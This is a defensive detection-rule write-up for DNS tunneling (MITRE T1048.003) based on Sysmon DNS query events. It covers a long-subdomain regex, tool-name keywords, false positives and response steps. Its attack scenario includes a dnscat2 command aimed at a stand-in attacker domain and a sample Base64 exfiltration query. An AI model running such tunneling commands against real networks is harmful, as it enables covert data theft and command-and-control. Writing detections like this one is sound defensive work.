# T1048.003 — DNS Tunneling via Unusually Long Query Names

| Field | Value |
|-------|-------|
| **Technique** | [T1048.003](https://attack.mitre.org/techniques/T1048/003/) |
| **Tactic** | Exfiltration / Command and Control |
| **Severity** | Medium |
| **Author** | Sahil Singhi |
| **Status** | Experimental |
| **Log Source** | Sysmon EventID 22 (dns_query) |

## Detection Logic

This rule detects DNS tunneling by identifying two patterns in Sysmon DNS query events (EventID 22):

1. **Long subdomain detection**: Query names matching the regex `.*[a-z0-9]{30,}.*` — a subdomain segment containing 30+ consecutive alphanumeric characters. Legitimate DNS names use meaningful words, not long random strings. DNS tunneling tools encode data in Base64 or hex, producing long encoded subdomain strings.

2. **Known tool signatures**: Query names containing patterns associated with known DNS tunneling tools: `.dnscat`, `.iodine`, `dnstunnel`, `dns2tcp`.

Requires Sysmon with DNS query logging (EventID 22) enabled. This event captures DNS queries made by all processes.

## Attack Scenario

An attacker uses dnscat2 to establish a covert C2 channel through the corporate DNS resolver (which typically allows all outbound DNS queries):
```
dnscat.exe --dns domain=attacker-tunnel-domain.com --secret=mysecret
```
Data is encoded in Base64 and sent as DNS A-record queries:
```
aGVsbG93b3JsZHRoaXNpc2FiYXNlNjRlbmNvZGVkZG5zcXVlcnk.c2.attacker-tunnel-domain.com
```
The attacker's DNS server responds with encoded commands. All traffic uses standard DNS port 53, bypassing most firewall rules.

## False Positives

- **CDNs with long encoded subdomains**: Content delivery networks (Akamai, Cloudflare) sometimes use long encoded subdomains for session or routing purposes. Whitelist known CDN domains.
- **Base64-encoded tracking URLs**: Analytics and marketing platforms may use long encoded subdomains. Identify and whitelist specific domains.
- **DNSSEC/DANE**: Some DNSSEC implementations generate long record names. Typically these are not 30+ character alphanumeric strings in the subdomain portion.

## Response Actions

1. **Block the suspect domain** at the DNS resolver and firewall immediately.
2. **Identify all hosts** that queried the same domain using DNS server logs.
3. **Analyze the full DNS query sequence** — decode the Base64/hex subdomain portions to reveal the actual commands/data.
4. **Determine exfiltration scope** — calculate total data volume from the number and size of DNS queries.
5. **Isolate affected hosts** and begin IR process.
6. **Configure DNS logging** and consider DNS filtering (DNS RPZ, Cisco Umbrella) to block malicious domains proactively.

## References

- [MITRE ATT&CK T1048.003](https://attack.mitre.org/techniques/T1048/003/)
- [Palo Alto Unit42: DNS tunneling](https://unit42.paloaltonetworks.com/dns-tunneling-how-dns-can-be-abused-by-malicious-actors/)
- [SigmaHQ: Long DNS query](https://github.com/SigmaHQ/sigma/blob/master/rules/windows/dns_query/dns_query_win_susp_long_query.yml)
